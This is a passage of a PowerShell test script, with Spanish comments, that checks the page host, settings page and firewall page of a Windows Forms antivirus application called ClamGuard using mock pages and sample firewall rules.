# Tras Application.DoEvents el hilo se queda con el contexto de sincronizacion
# por defecto y la continuacion de una accion iria a otro hilo (en la aplicacion,
# Application.Run mantiene el de Windows Forms): se repone antes de cada accion.
function Set-UiContext { [System.Threading.SynchronizationContext]::SetSynchronizationContext((New-Object System.Windows.Forms.WindowsFormsSynchronizationContext)) }
# Add-Type no acepta un .exe como referencia: se usa una copia con extension .dll
$refDll = Join-Path $work 'ClamGuard.Ref.dll'
Copy-Item $Exe $refDll -Force
Add-Type -ReferencedAssemblies $refDll, 'System.Windows.Forms', 'System.Drawing' -TypeDefinition @"
using System;
public class TestPage : ClamGuard.PageBase
{
    public static int CreatedCount;
    public int Shown;
    public int Hidden;
    public bool Dirty;
    public bool Scrolls = true;
    public TestPage() { CreatedCount++; }
    public override void OnPageShown() { Shown++; }
    public override void OnPageHidden() { Hidden++; }
    public override bool IsDirty { get { return Dirty; } }
    public override bool HostScrolls { get { return Scrolls; } }
}
public class ActionTestPage : ClamGuard.PageBase
{
    public int Failures;
    public bool After;
    public void RunThrowing() { RunAction("Prueba", delegate { throw new InvalidOperationException("fallo"); }); }
    public void RunFaulted()
    {
        RunAction("Prueba", delegate
        {
            System.Threading.Tasks.TaskCompletionSource<bool> tcs = new System.Threading.Tasks.TaskCompletionSource<bool>();
            tcs.SetException(new InvalidOperationException("fallo"));
            return tcs.Task;
        }, delegate { After = true; });
    }
    public int WorkRuns;
    public void RunCounted() { RunAction("Prueba", delegate { WorkRuns++; return System.Threading.Tasks.Task.FromResult(0); }); }
    public void RunDoneThrows()
    {
        RunAction("Prueba", delegate { return System.Threading.Tasks.Task.FromResult(0); },
            delegate { throw new InvalidOperationException("final"); });
    }
    public System.Threading.Tasks.TaskCompletionSource<bool> Pending;
    public void RunPending()
    {
        Pending = new System.Threading.Tasks.TaskCompletionSource<bool>();
        RunAction("Prueba", delegate { return (System.Threading.Tasks.Task)Pending.Task; });
    }
    public void Report(bool running, string status) { ReportActionRunning(running, status); }
    protected override void OnActionFailed(Exception ex) { Failures++; }
}
"@
$pageHost = New-Object ClamGuard.PageHost
$pageHost.Register('a', { New-Object TestPage })
$pageHost.Register('b', { New-Object TestPage })
$pageHost.Register('c', { New-Object TestPage })
$pageHost.Register('d', { $p = New-Object TestPage; $p.Scrolls = $false; $p })
Check 'La pagina se crea al mostrarla por primera vez' ([TestPage]::CreatedCount -eq 0 -and $pageHost.Get('a') -eq $null)
$pa = $pageHost.Show('a')
Check 'Show crea la pagina y la devuelve' ([TestPage]::CreatedCount -eq 1 -and $pa -ne $null -and $pageHost.CurrentKey -eq 'a')
$null = $pageHost.Show('b')
$null = $pageHost.Show('a')
Check 'Volver a la misma pagina no la recrea' ([TestPage]::CreatedCount -eq 2 -and $pa.Shown -eq 2 -and $pa.Hidden -eq 1) "$([TestPage]::CreatedCount) $($pa.Shown) $($pa.Hidden)"
Check 'Current y Get devuelven la pagina' ($pageHost.Current -eq $pa -and $pageHost.Get('a') -eq $pa)
Check 'Una pagina por defecto hace scroll en el anfitrion' ($pageHost.ContentArea.AutoScroll -eq $true)
$pageHost.SetAppBusy($true)
$pc = $pageHost.Show('c')
Check 'Ocupado llega a paginas nuevas' ($pc.AppBusy -eq $true -and $pa.AppBusy -eq $true)
$pa.Dirty = $true
Check 'Cambios sin guardar impiden reiniciar' ($pageHost.SafeToRestart -eq $false)
$pa.Dirty = $false
Check 'Sin cambios se puede reiniciar' ($pageHost.SafeToRestart -eq $true)
$pd = $pageHost.Show('d')
Check 'Pagina que gestiona su scroll: el anfitrion no hace scroll' ($pageHost.ContentArea.AutoScroll -eq $false)
$null = $pageHost.Show('a')
Check 'Al volver a una pagina normal se reactiva el scroll' ($pageHost.ContentArea.AutoScroll -eq $true)

# Accion en curso comun (PageBase): RunAction avisa al empezar y al terminar, aunque falle.
$script:runCalls = New-Object System.Collections.ArrayList
$ap = New-Object ActionTestPage
$ap.ActionRunningHandler = [Action[bool, string]]{ param($running, $status) [void]$script:runCalls.Add("$running") }
Check 'Accion: sin accion se puede reiniciar' ((-not $ap.ActionRunning) -and $ap.SafeToRestart)
$ap.Report($true, 'Prueba')
Check 'Accion: en curso no se puede reiniciar' ($ap.ActionRunning -and -not $ap.SafeToRestart -and -not $ap.Enabled)
$ap.Report($false, $null)
Check 'Accion: al terminar se puede reiniciar' ((-not $ap.ActionRunning) -and $ap.SafeToRestart -and $ap.Enabled)
$script:runCalls.Clear()
$runErr = $null
try { $ap.RunThrowing() } catch { $runErr = $_.Exception.Message }
Check 'Accion: una tarea que lanza deja la accion terminada y avisa (true, false)' ($runErr -eq $null -and (-not $ap.ActionRunning) -and ($script:runCalls -join ',') -eq 'True,False' -and $ap.Failures -eq 1) "error=$runErr llamadas=$($script:runCalls -join ',') fallos=$($ap.Failures)"
$script:runCalls.Clear()
try { $ap.RunFaulted() } catch { $runErr = $_.Exception.Message }
Check 'Accion: una tarea con error deja la accion terminada y ejecuta el final' ($runErr -eq $null -and (-not $ap.ActionRunning) -and ($script:runCalls -join ',') -eq 'True,False' -and $ap.Failures -eq 2 -and $ap.After -and $ap.Enabled) "error=$runErr llamadas=$($script:runCalls -join ',') fallos=$($ap.Failures)"
$script:runCalls.Clear()
try { $ap.RunDoneThrows() } catch { $runErr = $_.Exception.Message }
Check 'Accion: un error al terminar no se escapa y se notifica' ($runErr -eq $null -and (-not $ap.ActionRunning) -and ($script:runCalls -join ',') -eq 'True,False' -and $ap.Failures -eq 3) "error=$runErr llamadas=$($script:runCalls -join ',') fallos=$($ap.Failures)"
$script:runCalls.Clear()
$ap.SetAppBusy($true)
$ap.RunCounted()
Check 'Accion: con la aplicacion ocupada no empieza ni avisa' ($ap.WorkRuns -eq 0 -and $script:runCalls.Count -eq 0 -and -not $ap.ActionRunning) "trabajo=$($ap.WorkRuns) llamadas=$($script:runCalls -join ',')"
$ap.SetAppBusy($false)
$ap.RunCounted()
Check 'Accion: libre si empieza' ($ap.WorkRuns -eq 1 -and ($script:runCalls -join ',') -eq 'True,False') "trabajo=$($ap.WorkRuns) llamadas=$($script:runCalls -join ',')"
$ap.Dispose()

# Pagina cerrada en mitad de la accion: la ventana se entera del final igualmente.
$script:runCalls.Clear()
$ap2 = New-Object ActionTestPage
$ap2.ActionRunningHandler = [Action[bool, string]]{ param($running, $status) [void]$script:runCalls.Add("$running") }
$ap2.RunPending()
$ap2.Dispose()
$ap2.Pending.SetResult($true)
for ($k = 0; $k -lt 20 -and $script:runCalls.Count -lt 2; $k++) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
Check 'Accion: con la pagina cerrada se avisa del final' (($script:runCalls -join ',') -eq 'True,False' -and -not $ap2.ActionRunning) "llamadas=$($script:runCalls -join ',')"

Section 'Interfaz: lista y tarjeta de resumen'
$slv = New-Object ClamGuard.StyledListView
$slv.Size = New-Object System.Drawing.Size 400, 200
[void]$slv.Columns.Add('Nombre', 200)
[void]$slv.Columns.Add('Fecha', 150)
$slv.EmptyText = 'No hay elementos'
$paintErr = $null
try {
    $bmp = New-Object System.Drawing.Bitmap 400, 200
    $slv.DrawToBitmap($bmp, (New-Object System.Drawing.Rectangle 0, 0, 400, 200))
    [void]$slv.Items.Add('uno')
    $slv.DrawToBitmap($bmp, (New-Object System.Drawing.Rectangle 0, 0, 400, 200))
    $bmp.Dispose()
} catch { $paintErr = $_.Exception.Message }
Check 'Lista: vacia con texto se pinta sin errores' ($paintErr -eq $null) "$paintErr"
Check 'Lista: sin borde, detalles y fila completa' ($slv.BorderStyle -eq [System.Windows.Forms.BorderStyle]::None -and $slv.View -eq [System.Windows.Forms.View]::Details -and $slv.FullRowSelect -and $slv.OwnerDraw -and $slv.EmptyText -eq 'No hay elementos')
Check 'Lista: filas de 32 px logicos' ($slv.SmallImageList -ne $null -and $slv.SmallImageList.ImageSize.Height -eq [int][Math]::Round(32 * [ClamGuard.Theme]::DpiScale)) "$($slv.SmallImageList.ImageSize)"
$slv.Dispose()
$sc = New-Object ClamGuard.SummaryCard -ArgumentList ([ClamGuard.Theme]::GlyphShield), ([ClamGuard.Theme]::AccentSoft), ([ClamGuard.Theme]::Accent)
$sc.Width = 700
$sc.Title = 'Titulo'
$sc.Detail = 'Detalle'
Check 'Resumen: expone Pill y Actions' ($sc.Pill -is [ClamGuard.StatusPill] -and $sc.Actions -is [System.Windows.Forms.FlowLayoutPanel] -and $sc.Title -eq 'Titulo' -and $sc.Detail -eq 'Detalle' -and $sc -is [ClamGuard.CardPanel] -and $sc.Dock -eq [System.Windows.Forms.DockStyle]::Top)
$sc.Dispose()

Section 'Interfaz: pagina Ajustes'
$settingsJson = Join-Path $env:CLAMGUARD_DATA 'settings.json'
$cgSettings = [ClamGuard.AppSettings]::Load()
$cgSettings.Save()
# Ask recibe un scriptblock: PowerShell lo convierte en el delegado.
$script:askCount = 0
$askYes = { param($t, $c, $b, $i)
    $script:askCount++
    if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNo) { [System.Windows.Forms.DialogResult]::Yes } else { [System.Windows.Forms.DialogResult]::OK }
}
function New-SettingsTestPage {
    $f = New-Object System.Windows.Forms.Form
    $f.ClientSize = New-Object System.Drawing.Size 1000, 800
    $p = New-Object ClamGuard.SettingsPage -ArgumentList $cgSettings, (New-Object ClamGuard.SettingsPageActions)
    $p.Dock = [System.Windows.Forms.DockStyle]::Fill
    $f.Controls.Add($p)
    $f.PerformLayout()
    $p.Ask = $askYes
    return ,@($f, $p)
}
$pair = New-SettingsTestPage
$sForm = $pair[0]; $sPage = $pair[1]
Check 'Ajustes: titulo de la pagina' ($sPage.Title -eq 'Ajustes')
Check 'Ajustes: sin cambios al abrir' (-not $sPage.IsDirty)
$origRemovable = $cgSettings.ScanRemovableDrives
$sPage.RemovableToggle.Toggle()
Check 'Ajustes: cambiar un interruptor marca cambios' ($sPage.IsDirty -and -not $sPage.SafeToRestart)
$sPage.Discard()
Check 'Ajustes: descartar vuelve al valor guardado' ((-not $sPage.IsDirty) -and $sPage.RemovableToggle.Checked -eq $origRemovable) "dirty=$($sPage.IsDirty) valor=$($sPage.RemovableToggle.Checked)"
$sPage.RemovableToggle.Toggle()
$saved = $sPage.TrySave()
$onDisk = [ClamGuard.AppSettings]::Load()
Check 'Ajustes: guardar persiste el cambio' ($saved -and $onDisk.ScanRemovableDrives -eq (-not $origRemovable) -and -not $sPage.IsDirty) "saved=$saved disco=$($onDisk.ScanRemovableDrives) dirty=$($sPage.IsDirty)"
$jsonBefore = [IO.File]::ReadAllText($settingsJson)
$saved = $sPage.TrySave()
$jsonAfter = [IO.File]::ReadAllText($settingsJson)
Check 'Ajustes: guardar sin cambios no altera la configuracion' ($saved -and $jsonBefore -eq $jsonAfter)
$emptyClam = Join-Path $work 'clamav-vacio'
New-Item -ItemType Directory -Path $emptyClam -Force | Out-Null
$sPage.ClamAvPathBox.Text = $emptyClam
$script:askNoCount = 0
$sPage.Ask = { param($t, $c, $b, $i) $script:askNoCount++; [System.Windows.Forms.DialogResult]::No }
$jsonBefore = [IO.File]::ReadAllText($settingsJson)
$saved = $sPage.TrySave()
$jsonAfter = [IO.File]::ReadAllText($settingsJson)
Check 'Ajustes: carpeta de ClamAV invalida y No no guarda' ((-not $saved) -and $sPage.IsDirty -and $jsonBefore -eq $jsonAfter -and $script:askNoCount -eq 1) "saved=$saved dirty=$($sPage.IsDirty) preguntas=$($script:askNoCount)"
$sPage.Discard()
$sPage.Ask = $askYes
$sPage.SetAppBusy($true)
Check 'Ajustes: ocupado deshabilita Guardar' ($sPage.SaveButton.Enabled -eq $false)
$sPage.SetAppBusy($false)
Check 'Ajustes: libre habilita Guardar' ($sPage.SaveButton.Enabled -eq $true)

$script:uninstallAsked = $false
$script:updatesAsked = $false
$script:actionCalls = New-Object System.Collections.ArrayList
$actPage = $null
try {
    $acts = New-Object ClamGuard.SettingsPageActions
    $acts.RequestUninstall = [Action]{ $script:uninstallAsked = $true }
    $acts.CheckUpdates = [Action]{ $script:updatesAsked = $true }
    $actPage = New-Object ClamGuard.SettingsPage -ArgumentList $cgSettings, $acts
    $actPage.ActionRunningHandler = [Action[bool, string]]{ param($running, $status) [void]$script:actionCalls.Add("$running") }
    $actPage.Ask = $askYes
    $actPage.FullUninstallButton.PerformClick()
    $actPage.CheckUpdatesButton.PerformClick()
} catch { Write-Host "    error: $($_.Exception.Message)" }
Check 'Ajustes: desinstalar completo pide la desinstalacion' ($script:uninstallAsked -eq $true)
Check 'Ajustes: buscar actualizaciones llama a la ventana principal' ($script:updatesAsked -eq $true)
$busyOk = $false
if ($actPage -ne $null) {
    $actPage.SetAppBusy($true)
    $busyOk = (-not $actPage.CheckUpdatesButton.Enabled) -and (-not $actPage.FullUninstallButton.Enabled)
    $actPage.SetAppBusy($false)
    $busyOk = $busyOk -and $actPage.CheckUpdatesButton.Enabled -and $actPage.FullUninstallButton.Enabled
}
Check 'Ajustes: ocupado deshabilita los botones de accion' $busyOk
$sigOk = $false; $quarOk = $false; $noticeOk = $false; $runOk = $false
if ($actPage -ne $null) {
    $sigButtons = @($actPage.ImportSignaturesButton, $actPage.RemoveSignaturesButton, $actPage.AllowListButton)
    $actPage.SetAppBusy($true)
    $sigOk = @($sigButtons | Where-Object { $_.Enabled }).Count -eq 0
    $quarOk = $actPage.OpenQuarantineButton.Enabled
    $noticeOk = $actPage.MaintenanceCard.Description.Length -gt 0
    $actPage.SetAppBusy($false)
    $sigOk = $sigOk -and @($sigButtons | Where-Object { -not $_.Enabled }).Count -eq 0
    $quarOk = $quarOk -and $actPage.OpenQuarantineButton.Enabled
    $noticeOk = $noticeOk -and $actPage.MaintenanceCard.Description.Length -eq 0
    # Accion larga del servicio (simulada): no se puede reiniciar y la ventana principal se entera.
    $setRunning = [ClamGuard.PageBase].GetMethod('ReportActionRunning', [Reflection.BindingFlags]'NonPublic,Instance')
    $setRunning.Invoke($actPage, @($true, 'Prueba'))
    $runOk = $actPage.ActionRunning -and -not $actPage.SafeToRestart -and -not $actPage.IsDirty -and ($script:actionCalls -join ',') -eq 'True'
    $setRunning.Invoke($actPage, @($false, $null))
    $runOk = $runOk -and (-not $actPage.ActionRunning) -and $actPage.SafeToRestart -and $actPage.Enabled -and ($script:actionCalls -join ',') -eq 'True,False'
    $actPage.Dispose()
}
Check 'Ajustes: ocupado deshabilita importar y quitar firmas y la lista de archivos seguros' $sigOk
Check 'Ajustes: ocupado deja abrir la cuarentena' $quarOk
Check 'Ajustes: ocupado explica en Mantenimiento por que no hay acciones' $noticeOk
Check 'Ajustes: con una accion del servicio en marcha no se reinicia y se avisa a la ventana' $runOk ($script:actionCalls -join ',')
Check 'Ajustes: la accion en curso la gestiona PageBase' ([ClamGuard.SettingsPageActions].GetProperty('ActionRunning') -eq $null)
Check 'SettingsDialog ya no existe' ($asm.GetType('ClamGuard.SettingsDialog') -eq $null)

$getState = [System.Windows.Forms.Control].GetMethod('GetState', [Reflection.BindingFlags]'NonPublic,Instance', $null, [Type[]]@([int]), $null)
function Test-OwnVisible($c) {
    # Visible es false en todo control de una ventana sin mostrar: se mira el estado propio.
    if ($getState -eq $null) { return $true }
    return [bool]$getState.Invoke($c, @([int]2))
}
function Get-Descendants($root) {
    $all = New-Object System.Collections.ArrayList
    $stack = New-Object System.Collections.Stack
    $stack.Push($root)
    while ($stack.Count -gt 0) {
        $c = $stack.Pop()
        foreach ($ch in $c.Controls) { [void]$all.Add($ch); $stack.Push($ch) }
    }
    return $all
}
function Get-CardOverflow($card) {
    $bad = New-Object System.Collections.ArrayList
    $limit = $card.ClientSize.Width
    $stack = New-Object System.Collections.Stack
    foreach ($ch in $card.Controls) { $stack.Push(@($ch, 0)) }
    while ($stack.Count -gt 0) {
        $item = $stack.Pop(); $c = $item[0]; $offset = [int]$item[1]
        if (-not (Test-OwnVisible $c)) { continue }
        $right = $offset + $c.Right
        if ($right -gt $limit) { [void]$bad.Add("$($c.GetType().Name) '$($c.Text)' $right > $limit") }
        foreach ($ch in $c.Controls) { $stack.Push(@($ch, ($offset + $c.Left))) }
    }
    return ,$bad
}
# Rueda del raton sobre un campo sin foco: no cambia el ajuste (desplaza la pagina).
$npiW = [Reflection.BindingFlags]'NonPublic,Instance'
$null = $sForm.Handle
$combo = $sPage.ThreatActionBox
$null = $combo.Handle
$comboBefore = $combo.SelectedIndex
$pt = $combo.PointToScreen((New-Object System.Drawing.Point 5, 5))
$wheelMsg = [System.Windows.Forms.Message]::Create($combo.Handle, 0x020A, [IntPtr](-120 * 65536), [IntPtr](($pt.Y * 65536) + ($pt.X -band 0xFFFF)))
$combo.GetType().GetMethod('WndProc', $npiW).Invoke($combo, [object[]]@($wheelMsg))
$num = $sPage.MaxFileSizeBox
$numBefore = $num.Value
$wheelArgs = [System.Windows.Forms.HandledMouseEventArgs]::new([System.Windows.Forms.MouseButtons]::None, 0, 5, 5, -120)
$num.GetType().GetMethod('OnMouseWheel', $npiW).Invoke($num, [object[]]@($wheelArgs))
Check 'Ajustes: la rueda sobre una lista sin foco no cambia el ajuste' ($combo -is [ClamGuard.WheelSafeComboBox] -and $combo.SelectedIndex -eq $comboBefore -and -not $sPage.IsDirty) "antes=$comboBefore despues=$($combo.SelectedIndex)"
Check 'Ajustes: la rueda sobre un numero sin foco no cambia el ajuste' ($num.Value -eq $numBefore -and -not $sPage.IsDirty) "antes=$numBefore despues=$($num.Value)"

# Un numero escrito sin confirmar (sin Intro ni salir del campo) ya cuenta como cambio.
$numEdit = @($num.Controls | Where-Object { $_ -is [System.Windows.Forms.TextBox] })[0]
$typed = [string]([int]$num.Value + 7)
$numEdit.Text = $typed
Check 'Ajustes: un numero escrito sin confirmar cuenta como cambio' ($sPage.IsDirty -and (Test-OwnVisible $sPage.SaveButton.Parent) -and $num.Text -eq $typed) "dirty=$($sPage.IsDirty) texto=$($num.Text)"
$sPage.Discard()
Check 'Ajustes: descartar quita el numero escrito' ((-not $sPage.IsDirty) -and $num.Text -eq [string]$numBefore) "texto=$($num.Text)"
$numEdit.Text = ''
Check 'Ajustes: un numero vacio mientras se escribe no se reescribe ni cuenta como cambio' ((-not $sPage.IsDirty) -and $num.Text -eq '') "texto=$($num.Text)"
$sPage.Discard()

$sForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
$sForm.PerformLayout()
$cards = @(Get-Descendants $sPage | Where-Object { $_ -is [ClamGuard.SectionCard] })
$overflow = New-Object System.Collections.ArrayList
foreach ($card in $cards) { foreach ($o in (Get-CardOverflow $card)) { [void]$overflow.Add($card.Title + ': ' + $o) } }
Check 'Ajustes: seis tarjetas' ($cards.Count -eq 6) "tarjetas: $($cards.Count)"
Check 'Ajustes: nada se sale de su tarjeta al 150 %' ($cards.Count -gt 0 -and $overflow.Count -eq 0) (($overflow | Select-Object -First 3) -join ' / ')
# La ultima fila no tapa la esquina redondeada inferior de la tarjeta.
$squareCorners = New-Object System.Collections.ArrayList
$bgArgb = [ClamGuard.Theme]::Background.ToArgb()
foreach ($c in (Get-Descendants $sPage)) { $null = $c.Handle }
foreach ($card in $cards) {
    if ($card.Width -lt 10 -or $card.Height -lt 10) { continue }
    $bmp = New-Object System.Drawing.Bitmap $card.Width, $card.Height
    try {
        $card.DrawToBitmap($bmp, (New-Object System.Drawing.Rectangle 0, 0, $card.Width, $card.Height))
        $px = $bmp.GetPixel($card.Width - 2, $card.Height - 2).ToArgb()
        if ($px -ne $bgArgb) { [void]$squareCorners.Add($card.Title + ' ' + $bmp.GetPixel($card.Width - 2, $card.Height - 2)) }
    } finally { $bmp.Dispose() }
}
Check 'Ajustes: las tarjetas conservan la esquina inferior redondeada' ($cards.Count -gt 0 -and $squareCorners.Count -eq 0) ($squareCorners -join ' / ')
$grayControls = New-Object System.Collections.ArrayList
foreach ($card in $cards) {
    foreach ($c in (Get-Descendants $card)) {
        if ($c -is [System.Windows.Forms.TextBoxBase] -or $c -is [System.Windows.Forms.ComboBox] -or $c -is [System.Windows.Forms.NumericUpDown] -or $c -is [System.Windows.Forms.ListBox]) { continue }
        if ($c.Parent -is [System.Windows.Forms.NumericUpDown]) { continue }
        if ($c.BackColor.ToArgb() -eq [System.Drawing.SystemColors]::Control.ToArgb()) { [void]$grayControls.Add($c.GetType().Name + " '" + $c.Text + "'") }
    }
}
Check 'Ajustes: ningun control de las tarjetas con el gris de Windows' ($grayControls.Count -eq 0) (($grayControls | Select-Object -First 4) -join ' / ')
$sForm.Dispose()

[ClamGuard.L10n]::Load('en')
$pair = New-SettingsTestPage
$eForm = $pair[0]; $ePage = $pair[1]
# Con ventana real (identificadores creados) las listas desplegables muestran el texto traducido.
foreach ($c in (Get-Descendants $ePage)) { $null = $c.Handle }
[ClamGuard.L10n]::Apply($ePage)
# Ocupado: el aviso de Mantenimiento y Actualizaciones tambien se traduce.
$ePage.SetAppBusy($true)
$accents = [char[]]@(0x00E1, 0x00E9, 0x00ED, 0x00F3, 0x00FA, 0x00F1, 0x00BF, 0x00A1)
$untranslated = New-Object System.Collections.ArrayList
foreach ($c in (Get-Descendants $ePage)) {
    if ($c -is [System.Windows.Forms.TextBoxBase] -or $c -is [System.Windows.Forms.ListBox] -or $c -is [System.Windows.Forms.NumericUpDown]) { continue }
    # El selector de idioma muestra cada idioma en su propio idioma.
    if ($c -is [System.Windows.Forms.ComboBox] -and $c.Items.Contains('English')) { continue }
    $text = [string]$c.Text
    if ($text.IndexOfAny($accents) -ge 0) { [void]$untranslated.Add($text) }
}
Check 'Ajustes: todo traducido al ingles' ($untranslated.Count -eq 0) (($untranslated | Select-Object -First 3) -join ' / ')
$ePage.SetAppBusy($false)
$eForm.Dispose()
[ClamGuard.L10n]::Load('es-ES')
$cgSettings.ScanRemovableDrives = $origRemovable
$cgSettings.Save()

Section 'Interfaz: pagina Cortafuegos'
Check 'FirewallDialog ya no existe' ($asm.GetType('ClamGuard.FirewallDialog') -eq $null)
function New-FwRule($name, $enabled, $dir, $action, $program, $proto, $port) {
    $r = New-Object ClamGuard.FirewallRule
    $r.Id = [Guid]::NewGuid().ToString(); $r.DisplayName = $name; $r.Enabled = $enabled
    $r.Direction = $dir; $r.Action = $action; $r.Program = $program; $r.Protocol = $proto; $r.LocalPort = $port
    return $r
}
function New-FwSnapshot {
    $s = New-Object ClamGuard.FirewallSnapshot
    $s.Status = "Domain: activo=True, entrada=Block, salida=Allow`r`nPrivate: activo=True, entrada=Block, salida=Allow`r`nPublic: activo=True, entrada=NotConfigured, salida=NotConfigured"
    $s.Elevated = $false
    $s.Rules.Add((New-FwRule 'CG-app' $true 'Inbound' 'Allow' 'C:\app.exe' '' ''))
    $s.Rules.Add((New-FwRule 'CG-app (salida)' $true 'Outbound' 'Allow' 'C:\app.exe' '' ''))
    $s.Rules.Add((New-FwRule 'Web' $true 'Inbound' 'Allow' 'Any' 'TCP' '80'))
    $s.Rules.Add((New-FwRule 'Telnet' $true 'Inbound' 'Block' 'Any' 'TCP' '23'))
    $s.Rules.Add((New-FwRule 'Viejo' $false 'Inbound' 'Allow' 'Any' 'UDP' '5000'))
    return $s
}
$fwProfiles = [ClamGuard.FirewallPage]::ParseProfiles((New-FwSnapshot).Status)
Check 'Cortafuegos: lee los tres perfiles' ($fwProfiles.Count -eq 3 -and $fwProfiles[0].Name -eq 'Domain' -and $fwProfiles[0].Enabled -and $fwProfiles[2].Inbound -eq 'NotConfigured') "perfiles=$($fwProfiles.Count)"
Check 'Cortafuegos: detecta el modo Normal' ([ClamGuard.FirewallPage]::DetectMode($fwProfiles) -eq 'active')
$fwBlock = [ClamGuard.FirewallPage]::ParseProfiles("Domain: activo=True, entrada=Block, salida=Block`r`nPublic: activo=True, entrada=Block, salida=Block")
$fwAllow = [ClamGuard.FirewallPage]::ParseProfiles("Domain: activo=True, entrada=Allow, salida=Allow")
$fwMixed = [ClamGuard.FirewallPage]::ParseProfiles("Domain: activo=True, entrada=Allow, salida=Allow`r`nPublic: activo=False, entrada=Block, salida=Allow")
Check 'Cortafuegos: detecta Bloquear todo, Permitir todo y personalizado' ([ClamGuard.FirewallPage]::DetectMode($fwBlock) -eq 'blockall' -and [ClamGuard.FirewallPage]::DetectMode($fwAllow) -eq 'allowall' -and [ClamGuard.FirewallPage]::DetectMode($fwMixed) -eq 'custom')
Check 'Cortafuegos: un error no da perfiles' (([ClamGuard.FirewallPage]::ParseProfiles('Error: acceso denegado')).Count -eq 0)

$fwPage = $null
try {
    $fwPage = New-Object ClamGuard.FirewallPage
    $script:askCount = 0
    $fwPage.Ask = $askYes
    Check 'Cortafuegos: pagina con titulo y estado' ($fwPage -is [ClamGuard.PageBase] -and $fwPage.Title -eq 'Cortafuegos' -and $fwPage.Subtitle.Length -gt 0 -and -not $fwPage.HostScrolls)
    Check 'Cortafuegos: listas con estilo y texto si estan vacias' ($fwPage.ProgramsList -is [ClamGuard.StyledListView] -and $fwPage.PortsList -is [ClamGuard.StyledListView] -and $fwPage.RulesList -is [ClamGuard.StyledListView] -and $fwPage.ProgramsList.EmptyText.Length -gt 0)
    Check 'Cortafuegos: tarjeta de resumen' ($fwPage.Summary -is [ClamGuard.SummaryCard] -and $fwPage.Summary.Title.Length -gt 0)
    $fwPage.ApplySnapshot((New-FwSnapshot))
    Check 'Cortafuegos: programas con regla de entrada (sin repetir)' ($fwPage.ProgramsList.Items.Count -eq 1 -and $fwPage.ProgramsList.Items[0].Text -eq 'CG-app') "n=$($fwPage.ProgramsList.Items.Count)"
    Check 'Cortafuegos: puertos de entrada activos' ($fwPage.PortsList.Items.Count -eq 2) "n=$($fwPage.PortsList.Items.Count)"
    Check 'Cortafuegos: reglas activas' ($fwPage.RulesList.Items.Count -eq 4) "n=$($fwPage.RulesList.Items.Count)"
    Check 'Cortafuegos: modo actual y seleccionado' ($fwPage.CurrentMode -eq 'active' -and $fwPage.SelectedMode -eq 'active') "actual=$($fwPage.CurrentMode) sel=$($fwPage.SelectedMode)"
    Check 'Cortafuegos: estado activo en el resumen' ($fwPage.Summary.Pill.Text -eq 'Activo') "pill=$($fwPage.Summary.Pill.Text)"
    Check 'Cortafuegos: subtitulo descriptivo tras consultar' ($fwPage.Subtitle -eq 'Administra el cortafuegos de Windows: modo, programas y puertos.') "sub=$($fwPage.Subtitle)"
    $fwWidth = [ClamGuard.FirewallPage].GetField('MaxColumnWidth', [Reflection.BindingFlags]'NonPublic,Static').GetRawConstantValue()
    Check 'Cortafuegos: ancho maximo de columna como las demas paginas' ($fwWidth -eq 1040) "ancho=$fwWidth"
    $fwPage.PortFilter = 'allow'
    $nAllow = $fwPage.PortsList.Items.Count
    $fwPage.PortFilter = 'block'
    $nBlock = $fwPage.PortsList.Items.Count
    $fwPage.PortFilter = 'all'
    Check 'Cortafuegos: filtro de puertos abiertos y cerrados' ($nAllow -eq 1 -and $nBlock -eq 1 -and $fwPage.PortsList.Items.Count -eq 2) "abiertos=$nAllow cerrados=$nBlock"

    $web = @($fwPage.PortsList.Items | Where-Object { $_.Text -eq 'Web' })[0]
    $web.Selected = $true
    $onClick.Invoke($fwPage.EditPortButton, @([EventArgs]::Empty))
    Check 'Cortafuegos: editar carga el puerto y el protocolo' ($fwPage.PortBox.Text -eq '80' -and [string]$fwPage.ProtocolBox.SelectedItem -eq 'TCP' -and $fwPage.EditingRuleName -eq 'Web') "puerto=$($fwPage.PortBox.Text) regla=$($fwPage.EditingRuleName)"

    $fwPage.PortBox.Text = 'abc'
    $script:askCount = 0
    $onClick.Invoke($fwPage.OpenPortButton, @([EventArgs]::Empty))
    Check 'Cortafuegos: puerto no valido avisa y no hace nada' ($script:askCount -eq 1 -and -not $fwPage.ActionRunning) "avisos=$($script:askCount)"

    if (-not [ClamGuard.Firewall]::IsElevated) {
        $script:askCount = 0
        $onClick.Invoke($fwPage.ApplyModeButton, @([EventArgs]::Empty))
        Check 'Cortafuegos: sin permisos, aplicar modo avisa y no hace nada' ($script:askCount -eq 1 -and -not $fwPage.ActionRunning) "avisos=$($script:askCount)"
    }

    $fwPage.SelectedMode = 'allowall'
    Check 'Cortafuegos: se puede elegir otro modo' ($fwPage.SelectedMode -eq 'allowall')

    $fwButtons = @($fwPage.ApplyModeButton, $fwPage.ResetDefaultsButton, $fwPage.AddProgramButton, $fwPage.RemoveProgramButton, $fwPage.OpenPortButton, $fwPage.ClosePortButton, $fwPage.EditPortButton, $fwPage.SavePortButton)
    Check 'Cortafuegos: libre sin aviso de operacion' ((-not $fwPage.BusyNoticeShown) -and $fwPage.ApplyModeButton.Enabled -and $fwPage.AddProgramButton.Enabled -and $fwPage.OpenPortButton.Enabled -and $fwPage.ResetDefaultsButton.Enabled)
    $fwPage.SetAppBusy($true)
    $enabledBusy = @($fwButtons | Where-Object { $_.Enabled })
    Check 'Cortafuegos: ocupado deshabilita las acciones y muestra el aviso' ($enabledBusy.Count -eq 0 -and $fwPage.BusyNoticeShown) "habilitados=$($enabledBusy.Count) aviso=$($fwPage.BusyNoticeShown)"
    $fwPage.SetAppBusy($false)
    Check 'Cortafuegos: al terminar se habilitan otra vez' ((-not $fwPage.BusyNoticeShown) -and $fwPage.ApplyModeButton.Enabled -and $fwPage.OpenPortButton.Enabled)
    # Su propia accion ocupa la ventana, pero el aviso es solo para operaciones de otros.
    $fwSetRunning = [ClamGuard.PageBase].GetMethod('ReportActionRunning', [Reflection.BindingFlags]'NonPublic,Instance')
    $fwSetRunning.Invoke($fwPage, @($true, 'Aplicando...'))
    $fwPage.SetAppBusy($true)
    $fwOwnNotice = $fwPage.BusyNoticeShown
    $fwPage.SetAppBusy($false)
    $fwSetRunning.Invoke($fwPage, @($false, $null))
    Check 'Cortafuegos: su propia accion no muestra el aviso de otra operacion' (-not $fwOwnNotice)

    $errSnap = New-Object ClamGuard.FirewallSnapshot
    $errSnap.Status = 'Error: acceso denegado'
